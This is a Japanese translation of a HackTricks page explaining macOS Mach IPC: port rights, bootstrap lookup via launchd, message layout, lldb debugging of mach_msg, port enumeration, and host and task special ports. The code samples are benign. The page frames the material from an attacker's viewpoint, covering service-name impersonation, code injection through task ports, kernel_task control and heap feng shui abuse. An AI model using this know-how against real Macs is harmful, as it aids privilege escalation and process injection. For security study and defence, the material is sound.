# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - プロセス間通信

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span>ポートを介したMachメッセージング

### <span class="translation-source-anchor" id="basic-information"></span>基本情報

Machでは、リソースを共有するための**最小単位**として**タスク**を使用し、各タスクには**複数のスレッド**を含めることができます。これらの**タスクとスレッドは、POSIXのプロセスとスレッドに1対1で対応しています**。

タスク間の通信はMachプロセス間通信（IPC）を介して行われ、一方向の通信チャネルを使用します。**メッセージはポート間で転送されます**。ポートはカーネルが管理する**メッセージキュー**のようなものです。

**ポート**はMach IPCの**基本**要素です。メッセージの**送信と受信**に使用できます。

各プロセスには**IPCテーブル**があり、そこにはそのプロセスの**Machポート**が格納されています。Machポートの名前は実際には数値（カーネルオブジェクトへのポインター）です。

プロセスは、権限を付与したポート名を**別のタスクに**送信することもできます。するとカーネルによって、そのエントリーが**相手のタスクのIPCテーブル**に表示されます。

### <span class="translation-source-anchor" id="port-rights"></span>ポート権限

タスクが実行できる操作を定めるポート権限は、この通信の要です。利用可能な**ポート権限**は次のとおりです（[定義はこちら](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)）：<sup>[[1]](#references)</sup>

- **受信権限**は、ポートに送信されたメッセージの受信を可能にします。MachポートはMPSC（複数の送信者、単一の受信者）キューです。つまり、システム全体で各ポートに対する**受信権限は1つだけ**です（パイプの場合は、複数のプロセスが1つのパイプの読み取り側に対するファイル記述子をそれぞれ保持できます）。
  - **受信権限を持つタスク**はメッセージを受信でき、メッセージを送信できるようにする**送信権限を作成**できます。元々、ポートの受信権限を持つのは**所有タスクのみ**です。
  - 受信権限の所有者が**終了する**か、そのタスクを強制終了すると、**送信権限は無効になります（デッドネーム）**。
- **送信権限**は、ポートへのメッセージ送信を可能にします。
  - 送信権限は**複製**できます。送信権限を持つタスクはそれを複製し、**第三のタスクに付与**できます。
  - **ポート権限**は、Machメッセージを介して**渡す**こともできます。
- **一回限りの送信権限**は、ポートにメッセージを1つ送信でき、その後消滅します。
  - この権限は**複製** **できません**が、**移動**できます。
- **ポートセット権限**は単一のポートではなく、_ポートセット_ を表します。ポートセットからメッセージを取り出すと、セットに含まれるポートのいずれかからメッセージが取り出されます。ポートセットを使うと複数のポートを同時に監視できます。Unixの`select`/`poll`/`epoll`/`kqueue`とよく似ています。
- **デッドネーム**は実際のポート権限ではなく、単なるプレースホルダーです。ポートが破棄されると、そのポートに対する既存のポート権限はすべてデッドネームになります。

**タスクはSEND権限を他のタスクに転送**でき、相手がメッセージを返信できるようになります。**SEND権限は複製もできるため、タスクは権限を複製して第三のタスクに渡せます**。これに、中継プロセスである**ブートストラップサーバー**を組み合わせることで、タスク間の効率的な通信が可能になります。

### <span class="translation-source-anchor" id="file-ports"></span>ファイルポート

ファイルポートを使うと、ファイル記述子をMachポート（Machポート権限を使用）にカプセル化できます。指定したファイル記述子から`fileport`を`fileport_makeport`で作成し、`fileport`からファイル記述子を`fileport_makefd`で作成できます。

### <span class="translation-source-anchor" id="establishing-a-communication"></span>通信の確立

前述のとおり、Machメッセージを使って権利を送信できますが、Machメッセージを送信する権利をすでに持っていなければ、**権利を送信することはできません**。では、最初の通信はどのように確立されるのでしょうか？

このために**ブートストラップサーバー**（macでは**launchd**）が関与します。**誰でもブートストラップサーバーへのSEND権を取得できる**ため、別のプロセスにメッセージを送信する権利を要求できます。

1. タスク**A**は**新しいポート**を作成し、そのポートの**RECEIVE権**を取得します。
2. RECEIVE権を持つタスク**A**は、**そのポートのSEND権を生成します**。
3. タスク**A**は**ブートストラップサーバー**との**接続**を確立し、最初に生成したポートの**SEND権を送信します**。
   - ブートストラップサーバーへのSEND権は誰でも取得できることを覚えておきましょう。
4. タスクAは`bootstrap_register`メッセージをブートストラップサーバーに送信し、`com.apple.taska`のような名前に対して、**指定したポートを関連付けます**
5. タスク**B**は**ブートストラップサーバー**に問い合わせて、サービス名を**ブートストラップ検索**します（`bootstrap_lookup`）。ブートストラップサーバーが応答できるよう、タスクBは検索メッセージ内で、**以前に作成したポートへのSEND権**を送信します。検索に成功すると、**サーバーはタスクAから受け取ったSEND権を複製**し、**タスクBに送信します**。
   - ブートストラップサーバーへのSEND権は誰でも取得できることを覚えておきましょう。
6. このSEND権を使うと、**タスクB**は**タスクAに** **メッセージを** **送信**できます。
7. 双方向通信を行う場合、通常、タスク**B**は**RECEIVE**権と**SEND**権を持つ新しいポートを生成し、**SEND権をタスクAに渡します**。これにより、タスクAはタスクBにメッセージを送信できるようになります（双方向通信）。

ブートストラップサーバーは、タスクが名乗るサービス名を**認証できません**。つまり、**タスク**が**任意のシステムタスクになりすます**可能性があります。たとえば、**認証サービスの名前を偽って名乗り**、すべての要求を承認することもできます。

その後、Appleは**システム提供サービスの名前**を、**SIPで保護された**ディレクトリにある安全な設定ファイルに保存します。ディレクトリは`/System/Library/LaunchDaemons`と`/System/Library/LaunchAgents`です。各サービス名とともに、**関連するバイナリも保存されます**。ブートストラップサーバーは、**これらのサービス名それぞれに対するRECEIVE権を作成して保持します**。

これらの事前定義されたサービスでは、**検索の手順が少し異なります**。サービス名を検索すると、launchdがサービスを動的に起動します。新しい手順は次のとおりです。

- タスク**B**がサービス名のブートストラップ**検索**を開始します。
- **launchd**はタスクが実行中かどうかを確認し、実行されていなければ**起動します**。
- タスク**A**（サービス）が**ブートストラップチェックイン**を実行します（`bootstrap_check_in()`）。ここで**ブートストラップ**サーバーはSEND権を作成して保持し、**RECEIVE権をタスクAに移譲します**。
- launchdは**SEND権を複製してタスクBに送信します**。
- タスク **B** は、**RECEIVE** 権と **SEND** 権を持つ新しいポートを生成し、**SEND 権をタスク A に渡します**（svc）。これにより、タスク A は TASK B にメッセージを送信できます（双方向通信）。

ただし、このプロセスが適用されるのは、あらかじめ定義されたシステムタスクのみです。システム以外のタスクは引き続き従来の方法で動作するため、なりすましが可能になるおそれがあります。

> [!CAUTION]
> したがって、launchd がクラッシュするとシステム全体がクラッシュするため、launchd は決してクラッシュしてはなりません。

### <span class="translation-source-anchor" id="a-mach-message"></span>Mach メッセージ

[詳しい情報はこちら](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

本質的にはシステムコールである `mach_msg` 関数は、Mach メッセージの送受信に使用されます。この関数には、送信するメッセージを最初の引数として渡す必要があります。このメッセージは `mach_msg_header_t` 構造体で始まり、その後に実際のメッセージ内容が続きます。構造体は次のように定義されています。

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

_**receive 権**_ を持つプロセスは、Mach ポートでメッセージを受信できます。一方、**送信側**には、_**send**_ 権または _**send-once 権**_ が付与されます。send-once 権はメッセージを1つだけ送信するためのもので、送信後は無効になります。<sup>[[11]](#references)</sup>

最初のフィールド **`msgh_bits`** はビットマップです。

- 最上位ビットは、メッセージが複合メッセージであることを示すために使用されます（詳細は後述）。
- 3番目と4番目のビットはカーネルによって使用されます。
- 2バイト目の**下位5ビット**は、キーと値の組み合わせを送信するための別種のポートである**voucher**に使用できます。
- 3バイト目の**下位5ビット**は、**ローカルポート**に使用できます。
- 4バイト目の**下位5ビット**は、**リモートポート**に使用できます。

voucher、ローカルポート、リモートポートに指定できる型は次のとおりです（[**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)より）。<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

たとえば、`MACH_MSG_TYPE_MAKE_SEND_ONCE`を使用すると、このポートから派生した **send-once** **権**を**示し**、転送するよう指定できます。また、受信側が返信できないようにするには、`MACH_PORT_NULL`を指定することもできます。

簡単な**双方向通信**を実現するには、プロセスは Mach の**メッセージヘッダー**で**Mach ポート**を指定できます。このポートは _返信ポート_（**`msgh_local_port`**）と呼ばれ、メッセージの**受信側**が そのメッセージに**返信を送信**できます。

> [!TIP]
> 返信を期待する XPC メッセージ（`xpc_connection_send_message_with_reply` および `xpc_connection_send_message_with_reply_sync`）では、この種の双方向通信が使用されます。ただし、前述のように、双方向通信を実現するために**通常は別々のポートが作成されます**。

メッセージヘッダーのその他のフィールドは次のとおりです。

- `msgh_size`：パケット全体のサイズ。
- `msgh_remote_port`：このメッセージの送信先ポート。
- `msgh_voucher_port`：[Mach voucher](https://robert.sesek.com/2023/6/mach_vouchers.html)。
- `msgh_id`: 受信側によって解釈される、このメッセージのID。

> [!CAUTION]
> なお、**machメッセージは`mach port`を介して送信されます**。これは**単一の受信者**、**複数の送信者**による通信チャネルで、machカーネルに組み込まれています。**複数のプロセス**がmach portに**メッセージを送信**できますが、常に**読み取り可能なのは単一のプロセスだけ**です。

メッセージはまず **`mach_msg_header_t`** ヘッダーがあり、その後に**本体**、さらに（ある場合は）**トレーラー**が続きます。また、返信を許可することもできます。この場合、カーネルはメッセージを一方のタスクからもう一方のタスクへ渡すだけです。

**トレーラー**は、**カーネルがメッセージに追加する情報**（ユーザーは設定できません）であり、`MACH_RCV_TRAILER_<trailer_opt>`フラグを指定してメッセージ受信時に要求できます（要求できる情報は複数あります）。

#### <span class="translation-source-anchor" id="complex-messages"></span>複雑なメッセージ

ただし、追加のポート権限を渡したり、メモリを共有したりする、より**複雑な**メッセージもあります。この場合、カーネルはこれらのオブジェクトも受信側に送る必要があります。この場合、ヘッダーの最上位ビットである`msgh_bits`がセットされます。

渡すことのできるディスクリプターは[**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)で定義されています。<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

32ビットでは、すべてのディスクリプターのサイズは12バイトで、ディスクリプターの種類は11バイト目にあります。64ビットではサイズはさまざまです。

> [!CAUTION]
> カーネルはディスクリプターを一方のタスクからもう一方のタスクへコピーしますが、その前に**カーネルメモリ上にコピーを作成**します。「風水」として知られるこの手法は、プロセスに自身へディスクリプターを送信させ、**カーネルにデータをそのメモリへコピーさせる**ため、いくつかのエクスプロイトで悪用されてきました。その後、プロセスはメッセージを受信できます（カーネルがそれらを解放します）。
>
> **脆弱なプロセスにポート権限を送信する**ことも可能で、ポート権限は（プロセスがそれを処理していなくても）そのプロセス内に現れます。

### <span class="translation-source-anchor" id="mac-ports-apis"></span>MacのポートAPI

ポートはタスクの名前空間に関連付けられているため、ポートの作成や検索時にはタスクの名前空間も照会されます（詳細は`mach/mach_port.h`を参照）。<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: ポートを**作成**します。
  - `mach_port_allocate`は、**ポートセット**（ポートのグループに対する受信権）も作成できます。メッセージを受信すると、その送信元のポートが示されます。
- `mach_port_allocate_name`: ポートの名前を変更します（デフォルトでは32ビット整数）。
- `mach_port_names`: 対象からポート名を取得します。
- `mach_port_type`: 名前に対するタスクの権限を取得します。
- `mach_port_rename`: ポートの名前を変更します（FDに対するdup2のようなもの）。
- `mach_port_allocate`: 新しいRECEIVE、PORT_SET、またはDEAD_NAMEを割り当てます。
- `mach_port_insert_right`: RECEIVE権限を持つポートに新しい権限を作成します。
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: **machメッセージの送受信**に使う関数です。overwrite版では、メッセージ受信に別のバッファを指定できます（もう一方の版では同じバッファを再利用します）。

### <span class="translation-source-anchor" id="debug-mach_msg"></span>mach_msgのデバッグ

メッセージの送受信に使用されるのは **`mach_msg`** と **`mach_msg_overwrite`** なので、これらにブレークポイントを設定すれば、送受信されたメッセージを調べることができます。

デバッグ可能なアプリケーションのデバッグを開始すると、**`libSystem.B` が読み込まれ、この関数が使用されます**。

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

**`mach_msg`** の引数を確認するには、レジスタを調べます。引数は次のとおりです（[mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html) より）。

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

レジスタから値を取得します。

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

最初の引数を調べてメッセージヘッダーを確認します。

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

この種の `mach_msg_bits_t` は、応答を可能にするためによく使われます。

### <span class="translation-source-anchor" id="enumerate-ports"></span>ポートを列挙する

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

**name** はポートに割り当てられるデフォルトの名前です（最初の3バイトで**増加**していることを確認してください）。**`ipc-object`** は、ポートの一意な**難読化された** **識別子**です。\
**`send`** 権限のみを持つポートが、その所有者（ポート名＋PID）を**特定している**ことにも注目してください。\
また、**`+`** は**同じポートに接続された他のタスク**を示すために使われています。

[**procesxp**](https://www.newosxbook.com/tools/procexp.html) を使って、**登録済みサービス名**を確認することもできます（`com.apple.system-task-port` が必要なため、SIPは無効にしています）。

```
procesp 1 ports
```

このツールは、[http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz)からダウンロードしてiOSにインストールできます。

### <span class="translation-source-anchor" id="code-example"></span>コード例

**送信側**がポートを**割り当て**、名前 `org.darlinghq.example` の**送信権**を作成して**ブートストラップサーバー**に送信する一方で、送信側はその名前の**送信権**を要求して、それを使って **メッセージを送信**しています。<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>特権ポート

一部の特別なポートは、タスクがそのポートに対する **SEND** 権限を持つ場合、**特定の機密性の高い操作を実行したり、機密データにアクセスしたり**できます。攻撃者の観点では、こうしたポートの機能に加えて、**タスク間でSEND権限を共有できる**ことから、これらのポートは興味深い対象となります。

### <span class="translation-source-anchor" id="host-special-ports"></span>ホストの特別なポート

これらのポートは番号で表されます。

**SEND** 権限は **`host_get_special_port`** を呼び出すことで取得でき、**RECEIVE** 権限は **`host_set_special_port`** を呼び出すことで設定できます。ただし、どちらの呼び出しにも **`host_priv`** ポートが必要で、これにアクセスできるのはrootのみです。さらに、かつてはrootが **`host_set_special_port`** を呼び出して任意のポートを乗っ取り、たとえば `HOST_KEXTD_PORT` を乗っ取ってコード署名を回避することができました（現在はSIPによって阻止されています）。

これらは2つのグループに分けられます。**最初の7つのポートはカーネルが所有しており**、1番が`HOST_PORT`、2番が`HOST_PRIV_PORT`、3番が`HOST_IO_MASTER_PORT`、7番が`HOST_MAX_SPECIAL_KERNEL_PORT`です。\
番号**8** **から**始まるものは**システムデーモンが所有しており**、次のファイルで宣言されています。 [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **Host port**：プロセスがこのポートに対する**SEND**権限を持っている場合、そのルーチンを呼び出して**システム**の**情報**を取得できます。たとえば、次のようなものがあります。
  - `host_processor_info`：プロセッサ情報を取得
  - `host_info`：ホスト情報を取得
  - `host_virtual_physical_table_info`：仮想／物理ページテーブル（MACH_VMDEBUGが必要）
  - `host_statistics`：ホスト統計情報を取得
  - `mach_memory_info`：カーネルメモリのレイアウトを取得
- **Host Priv port**：このポートに対する**SEND**権限を持つプロセスは、起動データの表示やカーネル拡張機能の読み込みの試行など、**特権操作**を実行できます。この権限を得るには、**プロセスがrootである必要があります**。
  - さらに、**`kext_request`** APIを呼び出すには、**`com.apple.private.kext*`** という追加のエンタイトルメントが必要で、これらはAppleのバイナリにのみ付与されます。
  - 呼び出し可能なその他のルーチンは次のとおりです。
    - `host_get_boot_info`: Get `machine_boot_info()`
    - `host_priv_statistics`：特権統計情報を取得
    - `vm_allocate_cpm`：連続した物理メモリを割り当て
    - `host_processors`：ホストプロセッサへの送信権を取得
    - `mach_vm_wire`：メモリを常駐化
  - **root**はこの権限にアクセスできるため、`host_set_[special/exception]_port[s]`を呼び出して、**ホストの特殊ポートまたは例外ポートを乗っ取る**ことができます。

次を実行すると、**ホストのすべての特殊ポートを確認できます**。

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="task-special-ports"></span>タスク特殊ポート

これらは、広く知られたサービス用に予約されているポートです。`task_[get/set]_special_port`を呼び出して取得／設定できます。これらは`task_special_ports.h`に定義されています。

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

[こちら](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html)から：<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[タスク自身の送信権]：このタスクを制御するためのポートです。タスクに影響を与えるメッセージの送信に使用されます。**mach_task_self（下記の「タスクポート」を参照）** が返すポートです。
- **TASK_BOOTSTRAP_PORT**\[ブートストラップ送信権]：タスクのブートストラップポートです。他のシステムサービスポートを返すよう要求するメッセージの送信に使用されます。
- **TASK_HOST_NAME_PORT**\[ホスト自身の送信権]：このタスクを含むホストの情報を要求するためのポートです。**mach_host_self**が返すポートです。
- **TASK_WIRED_LEDGER_PORT**\[台帳の送信権]：このタスクがワイヤードカーネルメモリを割り当てる元を示すポートです。
- **TASK_PAGED_LEDGER_PORT**\[台帳送信権]：このタスクが既定のメモリ管理対象メモリを取得する元を示すポート。

### <span class="translation-source-anchor" id="task-ports"></span>タスクポート

もともとMachには「プロセス」はなく、「タスク」があり、これはスレッドを格納するコンテナに近いものと考えられていました。MachがBSDと統合されたとき、**各タスクはBSDプロセスと対応付けられました**。したがって、すべてのBSDプロセスはプロセスとして必要な詳細情報を備えており、すべてのMachタスクにも内部機構があります（存在しないPID 0、つまり`kernel_task`を除きます）。

これに関連する興味深い関数が2つあります。<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: 指定された`pid`に対応するタスクのポートのSEND権を取得し、指定された`target_task_port`に渡します（通常は`mach_task_self()`を使った呼び出し元タスクですが、別のタスクに対するSENDポートの場合もあります）。
- `pid_for_task(task, &pid)`: タスクへのSEND権を指定すると、そのタスクに対応するPIDを調べます。

タスク内で操作を行うには、タスク自身に対する`SEND`権が必要です。これは`mach_task_self()`を呼び出して取得します（この関数は`task_self_trap`（28）を使用します）。この権限により、タスクは次のような操作を実行できます。

- `task_threads`: タスクのスレッドに属するすべてのタスクポートへのSEND権を取得する
- `task_info`: タスクに関する情報を取得する
- `task_suspend/resume`: タスクを一時停止または再開する
- `task_[get/set]_special_port`
- `thread_create`: スレッドを作成する
- `task_[get/set]_state`: タスクの状態を制御する
- その他の関数は[**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)にあります

> [!CAUTION]
> タスクポートに対するSEND権があれば、**別のタスク**に対してもこのような操作を実行できることに注意してください。

さらに、タスクポートは **`vm_map`** ポートでもあり、呼び出し元は`vm_read()`や`vm_write()`などの関数を使って、タスク内の**メモリを読み取り、操作**できます。つまり、別のタスクのタスクポートに対するSEND権を持つタスクは、**そのタスクにコードを注入**できます。

**カーネルもタスク**であるため、誰かが **`kernel_task`** に対する**SEND権限**を取得できれば、カーネルに任意の処理を実行させることができます（脱獄）。

- `mach_task_self()`を呼び出すと、呼び出し元タスクに対するこのポートの**名前を取得**できます。このポートが**継承**されるのは **`exec()`** をまたぐ場合のみです。`fork()`で新しく作成されたタスクには新しいタスクポートが割り当てられます（例外として、suidバイナリで`exec()`を実行した後も新しいタスクポートが割り当てられます）。タスクを起動してそのポートを取得する唯一の方法は、`fork()`の実行中に[「ポートスワップ・ダンス」](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html)を行うことです。
- ポートへのアクセスには、次の制限があります（バイナリ`AppleMobileFileIntegrity`に含まれる`macos_task_policy`より）。
  - アプリに **`com.apple.security.get-task-allow`エンタイトルメント**がある場合、**同じユーザーのプロセスがタスクポートにアクセスできます**（デバッグ用にXcodeが追加することがよくあります）。**公証**のプロセスでは、製品版リリースでこれが許可されません。
  - **`com.apple.system-task-ports`** エンタイトルメントを持つアプリは、カーネルを除く**任意のプロセスの**タスクポートを取得できます。以前のバージョンでは **`task_for_pid-allow`** という名前でした。これはApple製アプリにのみ付与されます。
